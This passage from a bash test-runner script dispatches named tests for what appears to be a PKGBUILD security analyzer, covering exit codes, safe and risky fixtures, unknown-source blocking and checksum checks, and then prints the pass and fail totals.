fi

if should_run test_gate_disabled_config_exit4; then
    run_test test_gate_disabled_config_exit4 test_gate_disabled_config_exit4
fi

if should_run test_gate_internal_error_exit3_no_tsv; then
    run_test test_gate_internal_error_exit3_no_tsv test_gate_internal_error_exit3_no_tsv
fi

if should_run test_gate_unwritable_report_exit3_no_tsv; then
    run_test test_gate_unwritable_report_exit3_no_tsv test_gate_unwritable_report_exit3_no_tsv
fi

if should_run test_gate_missing_analyzer_exit3_no_tsv; then
    run_test test_gate_missing_analyzer_exit3_no_tsv test_gate_missing_analyzer_exit3_no_tsv
fi

if should_run test_save_outputs_report_failure_no_cache; then
    run_test test_save_outputs_report_failure_no_cache test_save_outputs_report_failure_no_cache
fi

if should_run test_gate_unknown_source_escalates; then
    run_test test_gate_unknown_source_escalates test_gate_unknown_source_escalates
fi

if should_run test_gate_depth3_only_reported; then
    run_test test_gate_depth3_only_reported test_gate_depth3_only_reported
fi

if should_run test_check_fixture_safe_and_risky; then
    run_test test_check_fixture_safe_and_risky test_check_fixture_safe_and_risky
fi

if should_run test_check_rejects_bad_pkgname; then
    run_test test_check_rejects_bad_pkgname test_check_rejects_bad_pkgname
fi

if should_run test_scan_installed_list; then
    run_test test_scan_installed_list test_scan_installed_list
fi

if should_run test_unknown_source_blocks; then
    run_test test_unknown_source_blocks test_unknown_source_blocks
fi

if should_run test_verify_version_contract; then
    run_test test_verify_version_contract test_verify_version_contract
fi

if should_run test_disabled_config_exit4; then
    run_test test_disabled_config_exit4 test_disabled_config_exit4
fi

if should_run test_config_section_present; then
    run_test test_config_section_present test_config_section_present
fi

if should_run test_analyzer_safe_fixture; then
    run_test test_analyzer_safe_fixture test_analyzer_safe_fixture
fi

if should_run test_analyzer_risky_fixture; then
    run_test test_analyzer_risky_fixture test_analyzer_risky_fixture
fi

if should_run test_analyzer_never_executes_pkgbuild; then
    run_test test_analyzer_never_executes_pkgbuild test_analyzer_never_executes_pkgbuild
fi

if should_run test_analyzer_unknown_source; then
    run_test test_analyzer_unknown_source test_analyzer_unknown_source
fi

if should_run test_analyzer_metadata_evidence_raw; then
    run_test test_analyzer_metadata_evidence_raw test_analyzer_metadata_evidence_raw
fi

if should_run test_analyzer_skip_comment_still_p7; then
    run_test test_analyzer_skip_comment_still_p7 test_analyzer_skip_comment_still_p7
fi

if should_run test_analyzer_multiline_skip_still_p7; then
    run_test test_analyzer_multiline_skip_still_p7 test_analyzer_multiline_skip_still_p7
fi

if should_run test_analyzer_checksum_algorithms; then
    run_test test_analyzer_checksum_algorithms test_analyzer_checksum_algorithms
fi

if should_run test_analyzer_rules_table_driven; then
    run_test test_analyzer_rules_table_driven test_analyzer_rules_table_driven
fi

printf '\n----------------------------------------\n'
printf '结果: %d PASS, %d FAIL\n' "$PASS_COUNT" "$FAIL_COUNT"
(( FAIL_COUNT == 0 ))
